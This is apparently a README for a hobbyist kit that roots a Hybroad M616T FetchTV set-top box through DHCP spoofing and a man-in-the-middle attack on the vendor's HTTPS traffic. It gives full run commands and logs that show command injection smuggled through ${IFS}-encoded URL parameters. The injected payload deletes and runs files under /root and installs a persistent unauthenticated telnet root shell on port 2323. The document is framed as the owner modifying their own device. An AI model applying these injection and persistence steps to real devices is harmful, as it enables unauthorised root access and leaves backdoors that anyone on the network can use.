# Python MITM and DHCP Injection Kit

Page-injection and payloads for the Hybroad M616T. May work on other vendor boxes (untested).

Using this runs a very real risk of making your Fetch box **unauthorised**. 
Only do this if you no longer wish to use the FetchTV service.

WiFi has not been tested.


## History:
Initial : Tested with "Abercrombie" software release and a "Factory Reset" fetch box.
2026-Nov-29 : Updated to more easily support "Ironstone Bay 4.8.1" in non-Factory Reset condition


## Method overview
Two methods are used: MITM injection and DHCP response.


**MITM Setup:**

From a powered down box, connect the Ethernet of the Set top box *directly* to a spare Ethernet of your host.

Configure your host's Ethernet IP to an unused network. Examples have the host as 192.168.50.1/24.

Ensure any host firewalls are disabled, re-enable afterwards. Ideally, use a spare laptop or Pi.

**DHCP Setup:**

Only need to be on the same Layer2 network, however you'll be racing your normal DHCP server so I recommend directly connecting Ethernet to your host, as per above.


## Procedure: MITM

Pros: This method is slightly safer as it makes a couple of non-destructive queries prior to injection.
Cons: A couple more steps.

**Step 1**

Determine the state of the box. Boot it up and confirm we can see DHCP requests, and watch the URL Requests that are being made.

Box off.
```sh
sudo python3 ./fetch_inject.py --iface 192.168.50.1 --host-ip 192.168.50.1
```
Box on. Watch the log messages.

We want to know - is the box looking for gen2.appcache 

```
hermes@T410:~/newbox$  sudo python3 ./fetch_inject.py --iface 192.168.50.1 --host-ip 192.168.50.1
no --payload given: dry run (logging only, nothing served)
{"seq":1,"t_mono_ns":11549122477800,"t_utc":"2026-11-28T23:17:55.486743+00:00","kind":"injection","dry_run":true,"payload":null,"route":null}
{"seq":2,"t_mono_ns":11549129130219,"t_utc":"2026-11-28T23:17:55.493393+00:00","kind":"mode","dhcp":true,"host_ip":"192.168.50.1","broadcast":"192.168.50.255"}
{"seq":3,"t_mono_ns":11549129634349,"t_utc":"2026-11-28T23:17:55.493896+00:00","kind":"ready","dns":"0.0.0.0:53","https":"0.0.0.0:443","dry_run":true}
{"seq":4,"t_mono_ns":11575438500842,"t_utc":"2026-11-28T23:18:21.802766+00:00","kind":"dhcp","client_ip":"0.0.0.0","mac":"0c:56:5c:ba:ba:ba","msgtype":1,"vendor_class":"hybroad"}
<snip>
{"seq":14,"t_mono_ns":11583857912368,"t_utc":"2026-11-28T23:18:30.222176+00:00","kind":"tls_sni","sni":"apis.fetchtv.com.au"}
{"seq":15,"t_mono_ns":11583889042496,"t_utc":"2026-11-28T23:18:30.253306+00:00","kind":"https","client_ip":"192.168.50.2","sni":"apis.fetchtv.com.au","method":"POST","path":"/v2/authenticate","user_agent":"Takin/3.0.0 (Linux arm ; U; en), FetchTV_STB_BCM7252S/3.7.12096 (FetchTV, M616T, Wired)"}
{"seq":16,"t_mono_ns":11583904625800,"t_utc":"2026-11-28T23:18:30.268888+00:00","kind":"dns","client_ip":"192.168.50.2","qname":"mw.fetchtv.com.au","qtype":1,"qclass":1}
{"seq":17,"t_mono_ns":11583907913288,"t_utc":"2026-11-28T23:18:30.272177+00:00","kind":"tls_sni","sni":"mw.fetchtv.com.au"}
{"seq":18,"t_mono_ns":11583913881517,"t_utc":"2026-11-28T23:18:30.278145+00:00","kind":"tls_sni","sni":"mw.fetchtv.com.au"}
{"seq":19,"t_mono_ns":11584450784880,"t_utc":"2026-11-28T23:18:30.815048+00:00","kind":"tls_sni","sni":"mw.fetchtv.com.au"}
{"seq":20,"t_mono_ns":11584470321048,"t_utc":"2026-11-28T23:18:30.834584+00:00","kind":"https","client_ip":"192.168.50.2","sni":"mw.fetchtv.com.au","method":"GET","path":"/v2/releases/v3/prod-es5/2026-05-18/1779068428_72609d8617b9aa1755bdd71daf94758d82230ef4/gen2.appcache","user_agent":"Takin/3.0.0 (Linux arm ; U; en), FetchTV_STB_BCM7252S/3.7.12096 (FetchTV, M616T, Wired)"}
```

OR sui_redirect.htm :
```
{"seq":1,"t_mono_ns":11784498174072,"t_utc":"2026-11-28T23:21:50.862439+00:00","kind":"injection","dry_run":false,"payload":"payload_persist.js","route":"*sui_redirect*"}
{"seq":2,"t_mono_ns":11784504920530,"t_utc":"2026-11-28T23:21:50.869183+00:00","kind":"mode","dhcp":true,"host_ip":"192.168.50.1","broadcast":"192.168.50.255"}
{"seq":3,"t_mono_ns":11784505430536,"t_utc":"2026-11-28T23:21:50.869692+00:00","kind":"ready","dns":"0.0.0.0:53","https":"0.0.0.0:443","dry_run":false}
<snip>
{"seq":24,"t_mono_ns":11818701483650,"t_utc":"2026-11-28T23:22:25.065747+00:00","kind":"https","client_ip":"192.168.50.3","sni":"mw.fetchtv.com.au","method":"GET","path":"/v2/releases/v3/prod-es5/2026-05-18/1779068428_72609d8617b9aa1755bdd71daf94758d82230ef4/sui_redirect.htm","user_agent":"Takin/3.0.0 (Linux arm ; U; en), FetchTV_STB_BCM7252S/3.7.12096 (FetchTV, M616T, Wired)"}
```


**Step 2**
If the box was requesting sui_redirect, go to Step 3.

If the box was requesting gen2.appcache and there is no sui_redirect URL, we will need to send a new manifest and appcache to the box.

This will clear some of the FetchTV cached items, ie: it is slightly destructive.

Box off.
```sh
sudo python3 fetch_inject.py --iface 192.168.50.1 --host-ip 192.168.50.1 --payload-route  '*gen2.appcache*' --payload gen2.appcache --payload-type raw --payload-mime text/cache-manifest  --log events.jsonl
```
Box on.

While booting, the TV should briefly display "Software updating, this may take a few minutes". It'll only take a few seconds though, our manifest is tiny.

Note this will install the appcache, it will not run it until a reboot.

If it worked, the screen will likley go black. Power the box off and continue to step 3.

Example:
```
{"seq":1,"t_mono_ns":11628444642792,"t_utc":"2026-11-28T23:19:14.808908+00:00","kind":"injection","dry_run":false,"payload":"gen2.appcache","route":"*gen2.appcache*"}
{"seq":2,"t_mono_ns":11628451459390,"t_utc":"2026-11-28T23:19:14.815722+00:00","kind":"mode","dhcp":true,"host_ip":"192.168.50.1","broadcast":"192.168.50.255"}
{"seq":3,"t_mono_ns":11628451983209,"t_utc":"2026-11-28T23:19:14.816245+00:00","kind":"ready","dns":"0.0.0.0:53","https":"0.0.0.0:443","dry_run":false}
{"seq":4,"t_mono_ns":11654661947576,"t_utc":"2026-11-28T23:19:41.026215+00:00","kind":"dhcp","client_ip":"0.0.0.0","mac":"0c:56:5c:ba:ba:ba","msgtype":1,"vendor_class":"hybroad"}
{"seq":5,"t_mono_ns":11654662155500,"t_utc":"2026-11-28T23:19:41.026417+00:00","kind":"dhcp_reply","mac":"0c:56:5c:ba:ba:ba","msgtype":2,"offered_ip":"192.168.50.2","dest":"192.168.50.255"}
<snip>
{"seq":13,"t_mono_ns":11662843654559,"t_utc":"2026-11-28T23:19:49.207918+00:00","kind":"tls_sni","sni":"apis.fetchtv.com.au"}
{"seq":14,"t_mono_ns":11662865137972,"t_utc":"2026-11-28T23:19:49.229401+00:00","kind":"dns","client_ip":"192.168.50.2","qname":"www.gstatic.com","qtype":1,"qclass":1}
{"seq":15,"t_mono_ns":11662878357323,"t_utc":"2026-11-28T23:19:49.242621+00:00","kind":"https","client_ip":"192.168.50.2","sni":"apis.fetchtv.com.au","method":"POST","path":"/v2/authenticate","user_agent":"Takin/3.0.0 (Linux arm ; U; en), FetchTV_STB_BCM7252S/3.7.12096 (FetchTV, M616T, Wired)"}
{"seq":16,"t_mono_ns":11662894040232,"t_utc":"2026-11-28T23:19:49.258303+00:00","kind":"dns","client_ip":"192.168.50.2","qname":"mw.fetchtv.com.au","qtype":1,"qclass":1}
{"seq":17,"t_mono_ns":11662902615127,"t_utc":"2026-11-28T23:19:49.266923+00:00","kind":"tls_sni","sni":"mw.fetchtv.com.au"}
<snip>
{"seq":20,"t_mono_ns":11663510011638,"t_utc":"2026-11-28T23:19:49.874275+00:00","kind":"https","client_ip":"192.168.50.2","sni":"mw.fetchtv.com.au","method":"GET","path":"/v2/releases/v3/prod-es5/2026-05-18/1779068428_72609d8617b9aa1755bdd71daf94758d82230ef4/gen2.appcache","user_agent":"Takin/3.0.0 (Linux arm ; U; en), FetchTV_STB_BCM7252S/3.7.12096 (FetchTV, M616T, Wired)"}
{"seq":21,"t_mono_ns":11663510254486,"t_utc":"2026-11-28T23:19:49.874517+00:00","kind":"serve","client_ip":"192.168.50.2","path":"/v2/releases/v3/prod-es5/2026-05-18/1779068428_72609d8617b9aa1755bdd71daf94758d82230ef4/gen2.appcache","bytes":31,"ctype":"text/cache-manifest"}
{"seq":22,"t_mono_ns":11663610259804,"t_utc":"2026-11-28T23:19:49.974523+00:00","kind":"tls_sni","sni":"mw.fetchtv.com.au"}
{"seq":23,"t_mono_ns":11663630848831,"t_utc":"2026-11-28T23:19:49.995112+00:00","kind":"https","client_ip":"192.168.50.2","sni":"mw.fetchtv.com.au","method":"GET","path":"/v2/releases/v3/prod-es5/2026-05-18/1779068428_72609d8617b9aa1755bdd71daf94758d82230ef4/sui_redirect.htm","user_agent":"Takin/3.0.0 (Linux arm ; U; en), FetchTV_STB_BCM7252S/3.7.12096 (FetchTV, M616T, Wired)"}
{"seq":24,"t_mono_ns":11663662509145,"t_utc":"2026-11-28T23:19:50.026772+00:00","kind":"tls_sni","sni":"mw.fetchtv.com.au"}
```

**Step 3**
Optional:

For good measure lets read the current homepage_url that is set. This is for future recovery if yours differs from mine, and it also tests if command injection works before going further.

Box off.
```sh
sudo python3 fetch_inject.py --iface 192.168.50.1 --host-ip 192.168.50.1 --show-homepage --via-page --log events.jsonl
```
Box on.

Among the log messages there should be some beacons, and ultimately, if it worked, it will complete with something like this:

```
# source: injected page on 192.168.50.1, 261 bytes
# read 261 bytes, 10 key=value lines
homepage_url=file:///home/fetchtv/sui/internet_test_redirect.html
```

Record the homepage URL for possible future use in case we mess it up. Hint: the DHCP injection changes it.

**Step 4**

No turning back from here. Run the injection.

Box off.
```sh
sudo python3 fetch_inject.py --iface 192.168.50.1 --host-ip 192.168.50.1 --payload-route '*sui_redirect*' --payload payload_persist.js --log events.jsonl
```
Box on.

This will attempt to install a wrapper on the box which opens up a permanent **unauthenticated telnet root shell** on port 2323, before then continuing boot.

Changes are backed-up, they can be removed, and all care is taken to try and make sure it fails-safe. **Read the injection script first** so you understand it.

Example:
```
{"seq":1,"t_mono_ns":11784498174072,"t_utc":"2026-11-28T23:21:50.862439+00:00","kind":"injection","dry_run":false,"payload":"payload_persist.js","route":"*sui_redirect*"}
{"seq":2,"t_mono_ns":11784504920530,"t_utc":"2026-11-28T23:21:50.869183+00:00","kind":"mode","dhcp":true,"host_ip":"192.168.50.1","broadcast":"192.168.50.255"}
{"seq":3,"t_mono_ns":11784505430536,"t_utc":"2026-11-28T23:21:50.869692+00:00","kind":"ready","dns":"0.0.0.0:53","https":"0.0.0.0:443","dry_run":false}

{"seq":19,"t_mono_ns":11818618268469,"t_utc":"2026-11-28T23:22:24.982532+00:00","kind":"https","client_ip":"192.168.50.3","sni":"apis.fetchtv.com.au","method":"POST","path":"/v2/authenticate","user_agent":"Takin/3.0.0 (Linux arm ; U; en), FetchTV_STB_BCM7252S/3.7.12096 (FetchTV, M616T, Wired)"}

{"seq":24,"t_mono_ns":11818701483650,"t_utc":"2026-11-28T23:22:25.065747+00:00","kind":"https","client_ip":"192.168.50.3","sni":"mw.fetchtv.com.au","method":"GET","path":"/v2/releases/v3/prod-es5/2026-05-18/1779068428_72609d8617b9aa1755bdd71daf94758d82230ef4/sui_redirect.htm","user_agent":"Takin/3.0.0 (Linux arm ; U; en), FetchTV_STB_BCM7252S/3.7.12096 (FetchTV, M616T, Wired)"}
{"seq":25,"t_mono_ns":11818701639946,"t_utc":"2026-11-28T23:22:25.065902+00:00","kind":"serve","client_ip":"192.168.50.3","path":"/v2/releases/v3/prod-es5/2026-05-18/1779068428_72609d8617b9aa1755bdd71daf94758d82230ef4/sui_redirect.htm","bytes":137,"ctype":"text/html"}

{"seq":38,"t_mono_ns":11821507181577,"t_utc":"2026-11-28T23:22:27.871445+00:00","kind":"https","client_ip":"192.168.50.3","sni":"mw.fetchtv.com.au","method":"GET","path":"/log?stage=clean&v=1.1.1.1%26rm%24%7BIFS%7D-f%24%7BIFS%7D%2Froot%2Fwrapper_stage.txt%24%7BIFS%7D%2Froot%2Fwrapper_install.txt%3B%23","user_agent":"Takin/3.0.0 (Linux arm ; U; en), FetchTV_STB_BCM7252S/3.7.12096 (FetchTV, M616T, Wired)"}
{"seq":39,"t_mono_ns":11821507322182,"t_utc":"2026-11-28T23:22:27.871584+00:00","kind":"beacon","client_ip":"192.168.50.3","query":"stage=clean&v=1.1.1.1%26rm%24%7BIFS%7D-f%24%7BIFS%7D%2Froot%2Fwrapper_stage.txt%24%7BIFS%7D%2Froot%2Fwrapper_install.txt%3B%23"}
{"seq":41,"t_mono_ns":11821510136947,"t_utc":"2026-11-28T23:22:27.874400+00:00","kind":"beacon","client_ip":"192.168.50.3","query":"stage=clean_settled&v=waited%202500ms"}
{"seq":43,"t_mono_ns":11821511085158,"t_utc":"2026-11-28T23:22:27.875348+00:00","kind":"beacon","client_ip":"192.168.50.3","query":"stage=stage_chunk&v=%2Froot%2Fwrapper_stage.txt%7Coff%3D0%7Clen%3D375%7Cw%3D375"}
{"seq":45,"t_mono_ns":11821515072881,"t_utc":"2026-11-28T23:22:27.879335+00:00","kind":"beacon","client_ip":"192.168.50.3","query":"stage=staged&v=%2Froot%2Fwrapper_stage.txt%7Ctotal%3D375%7Cexpected%3D375%7Cok%3Dtrue"}
{"seq":47,"t_mono_ns":11821516050192,"t_utc":"2026-11-28T23:22:27.880313+00:00","kind":"beacon","client_ip":"192.168.50.3","query":"stage=stage_chunk&v=%2Froot%2Fwrapper_install.txt%7Coff%3D0%7Clen%3D900%7Cw%3D900"}
{"seq":49,"t_mono_ns":11821517407957,"t_utc":"2026-11-28T23:22:27.881670+00:00","kind":"beacon","client_ip":"192.168.50.3","query":"stage=stage_chunk&v=%2Froot%2Fwrapper_install.txt%7Coff%3D900%7Clen%3D132%7Cw%3D132"}
{"seq":51,"t_mono_ns":11821518448711,"t_utc":"2026-11-28T23:22:27.882711+00:00","kind":"beacon","client_ip":"192.168.50.3","query":"stage=staged&v=%2Froot%2Fwrapper_install.txt%7Ctotal%3D1032%7Cexpected%3D1032%7Cok%3Dtrue"}
{"seq":53,"t_mono_ns":11821519046701,"t_utc":"2026-11-28T23:22:27.883309+00:00","kind":"beacon","client_ip":"192.168.50.3","query":"stage=trigger&v=1.1.1.1%26sh%24%7BIFS%7D%2Froot%2Fwrapper_install.txt%3B%23"}
{"seq":54,"t_mono_ns":11821519621728,"t_utc":"2026-11-28T23:22:27.883884+00:00","kind":"https","client_ip":"192.168.50.3","sni":"mw.fetchtv.com.au","method":"GET","path":"/log?stage=done&v=triggered","user_agent":"Takin/3.0.0 (Linux arm ; U; en), FetchTV_STB_BCM7252S/3.7.12096 (FetchTV, M616T, Wired)"}
```

If it worked, reboot the box, it'll start up like normal only there is now a root shell on it.

Box off.
```sh
sudo python3 ./fetch_inject.py --iface 192.168.50.1 --host-ip 192.168.50.1
```
Box on.

Once an IP is issued, from the host:
```sh
telnet 192.168.50.2 2323
```


## Procedure: DHCP

I recommend using the MITM method, up to and including Step 3. This is so you can collect the homepage_url value - we're going to overwrite it here.

YOLO: Just run this.

Don't have any other DHCP servers on the network as they will probably race (and beat) this one, so use a dedicated LAN segment. 

Or you could try adding option 64 to your LAN's DHCP server if you want to break all your fetch boxes (and who knows what else. Honestly IOT vendors cannot be trusted. It could break your Internet fridge for all I know. Don't to this, keep it all on the one LAN segment instead.).

Box off.
```sh
sudo python3 fetch_inject.py --host-ip 192.168.50.1 --dhcp-option 64='mw.fetchtv.com.au/sui_redirect' --plain-http --payload-route '*sui_redirect*' --payload payload_persist.js --log events.jsonl
```
Box on.

Logs will look similar to Step 4 above - check you can see the 'beacon' lines which will report status, and the final "log?stage=done&v=triggered" entry.

Inject has been applied but not active. Set the homepage back to default. (replace the dhcp-option with whatever yours is. I've looked at two boxes and it was the same on each but YMMV)

Box off.
```sh
sudo python3 fetch_inject.py --host-ip 192.168.50.1 --dhcp-option 64='file:///home/fetchtv/sui/internet_test_redirect.html' --log events.jsonl
```
Box on.

Once an IP is issued, from the host:
```sh
telnet 192.168.50.2 2323
```
